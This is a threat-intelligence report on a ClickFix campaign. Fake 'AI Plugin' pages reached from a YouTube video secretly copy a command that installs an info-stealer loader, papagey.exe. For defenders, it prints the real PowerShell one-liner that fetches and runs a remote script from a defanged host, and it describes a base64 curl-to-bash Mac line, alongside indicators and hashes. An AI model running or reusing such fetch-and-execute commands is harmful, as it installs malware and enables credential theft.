# Fake "AI Plugin" Pages Copy a Hidden ClickFix Command That Installs an Info-Stealer on Windows

Category: infrastructure-setup-patterns  
Published: 2026-12-17  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-ai-plugin-clickfix

A YouTube video that promises free ChatGPT Plus sends viewers to a setup guide, and a public write-up of one infection says the path ends on a page that asks them to paste one short line into PowerShell or the Mac Terminal. The line shown on the page names `claude[.]com` and looks harmless, but the Copy button puts a different command on the clipboard, and that command downloads a script from another host and runs it. On Windows the script fetches and tries to start a program called papagey.exe, which our static read on an analysis machine judges to be a loader for an info-stealer.

## What the reader sees

The video is titled "How to Get ChatGPT Plus for FREE in 2026 (GPT-6.2 Astra + Full Guide)". It went up on YouTube on 2026-12-07 and was still public and playable when we read YouTube's record of it on 2026-12-12. Nothing we found shows who posted it, whether the channel's owner or anyone else. Its description offers a "setup guide" on `rekonise[.]com`, a site that hands over a link only after the visitor completes a set of steps. When our sandbox loaded that page, the steps asked for a subscription to the channel and a like and a comment on the video, and the link stayed hidden, so we did not see where it leads. A public GitHub repository named fake-ai-plugin-infostealer, a write-up of one person's infection, says the description led to `plugin-share[.]net`.

![link unlock page asking for a subscription and a like before it shows the link](images/9696165011ba.png)

*The guide page behind the video\'s link\, as our sandbox loaded it on 2026\-12\-12\. We covered the user name\. Its counters are page events\, not infections\.*

The page at the end carries the title "AI Plugin" with the line "One plugin. Every AI." In December `plugin-share[.]net` and `my-pluginshare[.]net` served the same page, and in November an earlier version sat on `share-plugins[.]com`. On 2026-12-12 our sandbox loaded `my-pluginshare[.]net`, which answered with the fake page and showed the command `&claude[.]com/plugin` next to a Copy button, while a Mac visitor is shown `echo claude[.]com/plugin`.

![fake ai plugin page with an install guide and a copy button](images/e90a8b0083fd.png)

*The fake page as our sandbox loaded it on 2026\-12\-12\. The command on screen looks harmless\, and the Copy button puts a different one on the clipboard\.*

The page takes the text for its Copy button from its own `/api/install` address, which holds one line to display and a different line to copy for each system, and for Windows the copied line is the one below.

```
irm dev-gitools[.]pro|&(gal -d *e-Ex*)
```

It downloads a script from `dev-gitools[.]pro` and runs it on the spot, and nothing in it mentions `claude[.]com`. For a Mac the copied text is a base64 string that decodes to a curl command, which fetches a script from `appload19[.]tools` and pipes it straight into bash. The November page on `share-plugins[.]com` copied lines of the same kind that pointed at `supportpromo[.]shop` for Windows and `getpkg0[.]tools` for the Mac.

## How the attack works

We loaded the actor's hosts from our sandbox on 2026-12-12. The sandbox is a virtual machine in which the script's call to start a program was logged by a stub and not carried out.

The Windows script on `dev-gitools[.]pro` was live and came over plain HTTP, 10,966 bytes long. Under the sandbox's stubs it downloaded a ZIP archive, unpacked a file called papagey.exe of 840,192 bytes and called Start-Process on it. The stub blocked that call, so papagey.exe never ran on our machine. We also fetched the archive on its own through the script's `/aiplug/` path and found 588,707 bytes holding that one file. A copy of the script that urlscan.io stored from a scan on 2026-12-07 is 10,954 bytes long, so the script we received was a different file.

The write-up describes a ZIP archive of 631,433 bytes that held a papagey.exe of 895,488 bytes. Our papagey.exe has the same name and different bytes, and we have not shown that the two were built from the same code.

We fetched the Mac script and read it without running it. It came back as 2,255 bytes, the same file that urlscan.io stored on 2026-12-07. It is a copy of an installer for a developer tool under a made-up name. The archive it names returned 404 for both the arm64 and the x64 build, so the script stops at that download, and further on it would also stop on a variable that is never set. We infer that this script is a decoy for visitors that are not a Mac, and we do not know what a real Mac receives. Public scans of the same host show bash scripts posing as installers named Korcore, Ranlink and Lomkit, the one we fetched among them, at paths shaped like GitHub release downloads.

## What the code does

We read papagey.exe (sha256 `bcb81eab0e6257d6b4b1e96ac961ed8017be94bd89766adf35eaceda12d2f274`) on a REMnux analysis machine and did not run it. The archive and the program there matched the copies from the sandbox.

The strings we decoded from it include the path of dllhost.exe, a standard Windows program, along with the Windows functions used to write code into another process and start it there. From those strings we infer that papagey.exe is a loader that starts dllhost.exe and injects a library into it. The order of those steps was not recovered, so the injection is our reading of the strings and was not seen happening.

We rebuilt the inner library from the program and judge it to be an info-stealer, with high confidence for that kind of malware, and our read names no family. Among the decoded strings is the server name `tech-nano-plugins[.]net` with port 443, next to the names of Windows web functions and the word POST. We infer that this is the server where stolen data goes, and we found no web path for it and did not contact it.

The write-up's author reports that sessions taken from their computer were used about four hours later to post fake crypto-casino ads. That is the author's own account, and we have not checked it.

## Infrastructure

The two December landing hosts were registered through the same registrar, Internet Domain Service BS, with `plugin-share[.]net` on 2026-12-03 and `my-pluginshare[.]net` on 2026-12-07. The second one was registered at 16:55 UTC, about 55 minutes after the video went up, so we infer that it probably was not where the guide's link led when the video went up. A public scan of `my-pluginshare[.]net` on 2026-12-08 carried a tracking tag in its address whose value resembles the channel's name and does not match it. The November host `share-plugins[.]com` was registered through NameSilo on 2026-11-13, and by 2026-12-12 `plugin-share[.]net` no longer resolved while `share-plugins[.]com` answered with a 522 error.

On 2026-12-17 all three landing hosts resolved, `plugin-share[.]net` among them. The server name from papagey.exe, `tech-nano-plugins[.]net`, was registered on 2026-12-04 through SGADDRESS PTE. LTD.

On the Windows side, `dev-gitools[.]pro` was registered through Eranet on 2026-12-03. A third Windows host, `plugin-tool[.]pro`, was registered through Eranet on 2026-11-30 and appears in public scans of `/aiplug/` paths on 2026-12-01, and its name servers now read as domain-suspended. The November Windows host `supportpromo[.]shop` dates from 2025-11-23 at REG.RU, and its name servers now read as expired.

On the Mac side, `appload19[.]tools` was registered through Dynadot on 2026-11-30, and `getpkg0[.]tools` through Dynadot on 2026-11-08. The second one is on hold at the registry and has no name servers.

The indicator list also holds two more loader script hosts, `devtool[.]ruball[.]cl` and `installs78[.]tools`.

Public scan records show the same almost empty front page on `appload19[.]tools` and on four hosts of [windows-defender-cc-lure-repos](../windows-defender-cc-lure-repos/). That is weak evidence, so we infer, and have not shown, that the two campaigns use the same delivery back end, whether run by one group or offered as a service to several.

### Reach

We found no figure for how many people ran the command, and none of the numbers below counts victims. YouTube's record showed 10,341 views of the video on 2026-12-12 (verified, as a count of views). The guide page on `rekonise[.]com` showed 4,515 views, 965 unlocks and the line "+702 this week", without saying which counter that belongs to, when we loaded it the same day (verified, as the site's own counters). An unlock is an event in which a visitor was handed the hidden link, not a distinct person and not an infection. We have not seen that the hidden link leads to the fake page either. The write-up describes one infected computer, and that is the author's account (not verified by us).

## Behavioural indicators

These rows come from the page, from the Windows script as run under stubs and the Mac script as read in our sandbox, and from the static read of papagey.exe, and none of them was observed on a victim's computer.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| The copied command differs from the one on the page | The clipboard after pressing Copy, the page's `/api/install` answer | The page shows `&claude[.]com/plugin` or `echo claude[.]com/plugin`, and the clipboard receives `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)` or a base64 line |
| A downloaded script run from PowerShell | PowerShell script-block logging, where it is switched on | `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)`, or the same pattern with `supportpromo[.]shop` from the November page |
| The loader script fetched over plain HTTP | Proxy and DNS logs | `dev-gitools[.]pro`, with the archive under an `/aiplug/` path |
| An archive unpacked and a program started from it | Process start records | Expand-Archive followed by Start-Process on papagey.exe, 840,192 bytes in our copy |
| A script piped into bash on a Mac | Proxy and DNS logs, Terminal history | A base64 line that decodes to curl fetching from `appload19[.]tools` into bash, or `getpkg0[.]tools` from the November page |
| A server name inside papagey.exe | File analysis, DNS logs | `tech-nano-plugins[.]net`, port 443, decoded from the program's strings and never seen in use by us |

## What to do

**If you ran the command**

- Take the computer off the network, and from a different device that you trust change the passwords you used or saved in its browsers, starting with e-mail and banking, and sign out every other session.
- Treat every site where you were signed in on that computer as exposed, since the write-up describes stolen sessions being used within hours.
- Reinstalling Windows is the safer course, because we could not see everything the program does once it runs.
- On a Mac we do not know what the script installs, so take the same steps with the passwords and sessions and have the computer checked.

**For defenders**

- Search proxy and DNS logs for `plugin-share[.]net`, `my-pluginshare[.]net`, `share-plugins[.]com`, `dev-gitools[.]pro`, `plugin-tool[.]pro`, `supportpromo[.]shop`, `appload19[.]tools`, `getpkg0[.]tools`, `devtool[.]ruball[.]cl`, `installs78[.]tools` and `tech-nano-plugins[.]net`. Finding nothing does not prove that a computer is clean.
- Search files for papagey.exe and for the hash given above, and keep in mind that the write-up's copy has different bytes under the same name.
- A dllhost.exe started by papagey.exe would fit our reading of the program, an inference from its strings that we never saw running.
- Tell users that a page which asks them to paste a command into PowerShell or Terminal to get an AI subscription is a warning sign, and that what the Copy button puts on the clipboard can differ from the text on the screen.

## How this was found

The public repository fake-ai-plugin-infostealer, one person's write-up of their own infection, pointed us to this campaign, and we credit it. The rest of this page rests on our sandbox loads, our static read of papagey.exe and public records.

## Limits

Our sandbox loaded the landing pages and the loader hosts, ran the Windows loader script under stubs and blocked the start of papagey.exe, and we read the Mac script without running it. We read papagey.exe statically and did not run it, so its injection into dllhost.exe, its role as an info-stealer and the role of `tech-nano-plugins[.]net` are inferred from decoded strings, and we did not contact that server. We did not see where the guide's hidden link leads, what a real Mac receives or which malware family this is, and we did not check the write-up's own account. We cannot say who runs these hosts, who posted the video or how many people ran the command.

## Reading the indicators

- Each host is listed by its role, where a fake plugin page host serves the page with the Copy button, a loader script host serves the script that the copied command fetches, and the decoded server name is the name read out of papagey.exe.
- The hash on this page comes from the copy our analysis machine received on 2026-12-12. The write-up's archive and program have other hashes, and we have not shown how the two files relate.

## Indicators

11 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| loader script host | 7 |
| fake plugin page host | 3 |
| decoded server name | 1 |
